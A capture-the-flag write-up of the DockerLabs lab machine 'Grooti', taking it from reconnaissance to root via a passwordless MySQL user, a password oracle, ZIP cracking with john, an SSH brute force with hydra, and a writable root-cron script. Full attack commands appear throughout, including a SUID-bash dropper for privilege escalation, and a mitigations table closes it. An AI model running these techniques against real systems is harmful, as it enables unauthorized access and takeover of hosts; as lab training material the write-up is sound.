# 🌱 Grooti — CTF | DockerLabs

> _"I'm Grooti, you're... root?"_

Writeup for the vulnerable machine **Grooti** from [DockerLabs](https://dockerlabs.es/). Full walkthrough from initial reconnaissance to **root** — via a MySQL guest user, a password oracle, a cracked ZIP, an SSH brute force, and a root cron abusing a writable script.

|  |  |
|---|---|
| **Platform** | DockerLabs |
| **Difficulty** | Medium |
| **Techniques** | Web enumeration · Source-code recon · MySQL guest access · Password oracle · ZIP cracking (john) · SSH brute force (hydra) · Writable-script cron privesc |
| **Target IP** | `172.17.0.2` |
| **Attacker IP** | `172.17.0.1` |

* * *

## 📑 Table of Contents

1. [Reconnaissance](#-1-reconnaissance)
2. [Web enumeration](#-2-web-enumeration)
3. [MySQL — the `rocket` guest user](#-3-mysql--the-rocket-guest-user)
4. [The password oracle](#-4-the-password-oracle)
5. [Cracking the ZIP](#-5-cracking-the-zip)
6. [SSH brute force](#-6-ssh-brute-force)
7. [Privilege escalation — writable cron script](#-7-privilege-escalation--writable-cron-script)
8. [Attack chain summary](#-attack-chain-summary)
9. [Mitigations](#-mitigations)
10. [References](#-references)

* * *

## 🔍 1. Reconnaissance

We start with a service scan.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap scan](assets/01-nmap.png)

Three ports are open:

- **22/tcp** — OpenSSH 9.6p1
- **80/tcp** — Apache 2.4.58, title `Grooti's Web`
- **3306/tcp** — MySQL 8.0.42

* * *

## 🌐 2. Web enumeration

The website is a Groot-themed page, **"I AM GROOTI16"**, with three links — My Photos, My database, Ship invoices — and a teasing footer: *"I'm Grooti, you're... root?"*.

![Grooti website](assets/02-website.png)

The links point to `/imagenes/`, `/documentos/` and `/archives/`. The `README.txt` under `/imagenes/` hands us a clue:

```
http://172.17.0.2/imagenes/README.txt
```

![imagenes README](assets/03-imagenes-readme.png)

`(password1) Find where to put it ;)` — so `password1` is a password; we need to find where it's used. We keep it in mind.

Looking at the main page source, there's a telling comment:

![page source — Rocket](assets/04-source-rocket.png)

*"I think Rocket has entered my database..."* — that names a MySQL user: **`rocket`**. Port 3306 is open, so we try it.

* * *

## 🗄 3. MySQL — the `rocket` guest user

SSH needs a password we don't have yet, so we go for the database. `root` and `grooti` are denied, but **`rocket`** logs in with **no password**:

```bash
mysql -h 172.17.0.2 -P 3306 -u rocket --skip-ssl -p   # just press Enter
```

![MySQL as rocket](assets/05-mysql-rocket.png)

We read the database:

```sql
show databases;
use files_secret;
show tables;
select * from rutas;
```

![files_secret.rutas](assets/06-mysql-rutas.png)

The `rutas` table maps names to paths. The interesting one is `secret → /unprivate/secret`. We browse there.

* * *

## 🛸 4. The password oracle

```
http://172.17.0.2/unprivate/secret/
```

![Grooti Terminal](assets/07-terminal-form.png)

"Grooti Terminal Access" — a form with an *Access message* box and a *Number between 1 and 100*, plus a "Stream to Groot" button.

![terminal — test input](assets/08-terminal-whoami.png)

Watching the request in Burp, it POSTs to `generate.php` as `content=<msg>&number=<N>` — and the response is a **file download**. The `number` selects which `passwordN.txt` file you get back. It's a password oracle.

Fuzzing the numbers, most are troll fragments:

![fragments](assets/09-fragments.png)

`password1 → "Buen intento!"`, `password2 → "id"`, `password10 → "yoo"`, `password39 → "wh"` — dead ends. But `number=3` points the way:

![burp number=3](assets/10-burp-number3.png)

`password3.txt` returns *"Igual la fuerza bruta es un recurso..."*

![translate](assets/11-translate.png)

Translated: **"I suppose brute force is one option..."** — the box is telling us the finish is an SSH brute force. We just need the wordlist. The homepage said "GROOTI**16**", so we pull number **16**:

![burp number=16 → zip](assets/12-burp-number16-zip.png)

`number=16` returns `password16.zip` — an actual ZIP file, not text.

* * *

## 🔓 5. Cracking the ZIP

The zip is encrypted, so we crack it:

```bash
zip2john password16.zip > hash.vault
john --wordlist=/usr/share/wordlists/rockyou.txt hash.vault
```

![zip2john + john](assets/13-zip2john-crack.png)

Password found: **`password1`** — exactly the one `/imagenes/README.txt` handed us in step 2. *"Find where to put it"* = here. Inside is a 34-line password list:

```bash
unzip password16.zip   # password: password1
more password16.txt
```

![wordlist + hydra](assets/14-wordlist-hydra.png)

* * *

## 6. SSH brute force

We feed that small, targeted list to hydra against SSH:

```bash
hydra -l grooti -P password16.txt ssh://172.17.0.2
```

![hydra found](assets/15-hydra-found.png)

34 tries, done in seconds. Password found: **`YoSoYgRoOt`** ("Yo soy root" — *I am root*). We SSH in as `grooti`.

> ⚠ **Important detail:** brute-forcing SSH with a *huge* list like rockyou is pointless — SSH throttles to ~200 tries/min, so 14M passwords would take weeks. The whole point of the oracle + ZIP was to hand us a **34-word** list, which finishes instantly.

* * *

## 👑 7. Privilege escalation — writable cron script

First, the dead ends:

```bash
find / -perm -4000 2>/dev/null   # all standard Debian SUID binaries
sudo -l                           # grooti may not run sudo
```

Both obvious paths are closed on purpose. We look at `/opt`:

```bash
ls -la /opt
more /opt/cleanup.sh        # root:root, runs: bash /tmp/malicious.sh
ls -la /tmp/malicious.sh    # -rwxrw-r-- 1 root grooti  <-- writable by our group!
```

![cleanup.sh + malicious.sh](assets/16-cleanup-malicious.png)

`/opt/cleanup.sh` is `root:root` (we can't edit it) and does one thing: `bash /tmp/malicious.sh`. But `/tmp/malicious.sh` is owned `root:grooti` with group write — and **we're in the `grooti` group**, so we can rewrite it. A root cron fires `cleanup.sh` every minute (confirmed by watching `/tmp/mi_log_temporal.log` blink in and out).

> ⚠ **Important detail:** the launcher being locked down (`cleanup.sh` is root-only) means nothing if it executes a file **we** can write. The vulnerability is a root process running an attacker-writable script.

We overwrite `malicious.sh` with a SUID-bash dropper and wait one minute:

```bash
cat > /tmp/malicious.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
# after the root cron fires:
/tmp/rootbash -p
whoami
```

![rootbash](assets/17-rootbash.png)

```
# whoami
root
```

We grab the flag:

```bash
cd /root && cat grooti.txt
```

![root + flag](assets/18-root-flag.png)

🎉 **We are root!** Machine compromised.

* * *

## 🧩 Attack chain summary

```
Web enum  ──►  source comment  ──►  MySQL user "rocket" (no pass)
                                            │
                                            ▼
                      files_secret.rutas  ──►  /unprivate/secret oracle
                                            │
                       number=16 ──► password16.zip ──► john ──► wordlist
                                            │
                                            ▼
                    hydra SSH  ──►  grooti : YoSoYgRoOt
                                            │
            writable /tmp/malicious.sh (root cron)  ──►  SUID rootbash
                                            │
                                            ▼
                                       🏁 ROOT
```

* * *

## 🛡 Mitigations

| Flaw | Recommendation |
|---|---|
| Credentials leaked in web files / page source | Never store passwords or hints in web-reachable files or HTML comments |
| MySQL user with no password, bound to the network | Require strong passwords; don't expose 3306; drop guest/anonymous users |
| Password oracle returning arbitrary files | Validate and whitelist parameters; never let a number map straight to a file on disk |
| Weak SSH password reachable by brute force | Enforce strong passwords, rate-limiting / fail2ban, and key-based auth |
| Root cron executing a group-writable script | Root-run scripts (and everything they call) must not be writable by other users |

* * *

## 📚 References

- [GTFOBins](https://gtfobins.github.io/)
- [DockerLabs](https://dockerlabs.es/)
